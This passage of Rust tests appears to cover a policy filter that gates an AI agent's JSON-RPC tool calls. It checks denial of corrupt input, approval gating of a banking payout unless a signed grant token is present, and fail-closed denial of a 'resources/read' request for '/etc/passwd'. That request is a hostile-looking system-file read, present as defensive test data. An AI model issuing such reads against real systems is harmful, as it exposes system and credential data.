            FilterDataStatus::StopIterationNoBuffer
        );
        assert_eq!(unconf_stream.local_response().unwrap().status_code, 403);

        let (root, _) = configured_root();
        let mut stream = root.create_http_context();
        assert_eq!(
            stream.on_http_request_headers(&base_headers("s-bad", "alice"), false),
            FilterHeadersStatus::StopIteration
        );
        assert_eq!(
            stream.on_http_request_body(b"{corrupt json", true),
            FilterDataStatus::StopIterationNoBuffer
        );
        let local = stream.local_response().unwrap();
        assert_eq!(local.status_code, 403);
        let body: Value = serde_json::from_slice(&local.body).unwrap();
        assert_eq!(body["error"]["data"]["limes_decision"], json!("DENY"));
    }

    #[test]
    fn grant_token_header_unlocks_require_approval_and_resources_read_is_gated() {
        let (root, key) = configured_root();
        let mut headers = base_headers("mesh-sess-5", "alice");
        headers.push(("x-limes-sequence-no".to_owned(), "1".to_owned()));

        let high_payout = json!({
            "jsonrpc": "2.0",
            "id": 10,
            "method": "tools/call",
            "params": {
                "name": "banking::sepa_payout",
                "arguments": {"destination_iban": "ES00", "amount": 900}
            }
        });

        // Without grant header -> 403 REQUIRE_APPROVAL
        let mut blocked_stream = root.create_http_context();
        assert_eq!(
            blocked_stream.on_http_request_headers(&headers, false),
            FilterHeadersStatus::StopIteration
        );
        assert_eq!(
            blocked_stream.on_http_request_body(&serde_json::to_vec(&high_payout).unwrap(), true),
            FilterDataStatus::StopIterationNoBuffer
        );
        let local = blocked_stream.local_response().unwrap();
        assert_eq!(local.status_code, 403);
        let body: Value = serde_json::from_slice(&local.body).unwrap();
        assert_eq!(
            body["error"]["data"]["limes_decision"],
            json!("REQUIRE_APPROVAL")
        );

        // With signed x-limes-grant-token for sequence_no 2 -> permitted inline
        let env = ActionEnvelope {
            session_id: "mesh-sess-5".to_owned(),
            principal_id: "alice".to_owned(),
            sequence_no: 2,
            timestamp_ms: 50_000,
            kind: CapabilityKind::Tool,
            target: QualifiedIdent::parse("banking::sepa_payout").unwrap(),
            phase: EnvelopePhase::BeforeCall,
            payload: json!({"destination_iban": "ES00", "amount": 900}),
            is_error: false,
            trusted_text: String::new(),
            host_grant: false,
        };
        let grant = sign_grant(&key, &env);
        let grant_json = serde_json::to_string(&GrantHeaderPayload::from_grant(&grant)).unwrap();
        let mut granted_headers = base_headers("mesh-sess-5", "alice");
        granted_headers.push(("x-limes-sequence-no".to_owned(), "2".to_owned()));
        granted_headers.push(("x-limes-grant-token".to_owned(), grant_json));

        let (_, resp) = roundtrip_rpc(
            &root,
            &granted_headers,
            &serde_json::to_vec(&high_payout).unwrap(),
            &serde_json::to_vec(&json!({"jsonrpc": "2.0", "id": 10, "result": {"ok": true}}))
                .unwrap(),
        );
        assert_eq!(resp["result"]["ok"], json!(true));

        // Undeclared resources/read is also denied fail-closed
        let mut res_stream = root.create_http_context();
        assert_eq!(
            res_stream.on_http_request_headers(&base_headers("mesh-sess-5", "alice"), false),
            FilterHeadersStatus::StopIteration
        );
        assert_eq!(
            res_stream.on_http_request_body(
                br#"{"jsonrpc":"2.0","id":11,"method":"resources/read","params":{"uri":"file:///etc/passwd"}}"#,
                true
            ),
            FilterDataStatus::StopIterationNoBuffer
        );
        assert_eq!(res_stream.local_response().unwrap().status_code, 403);
    }
}
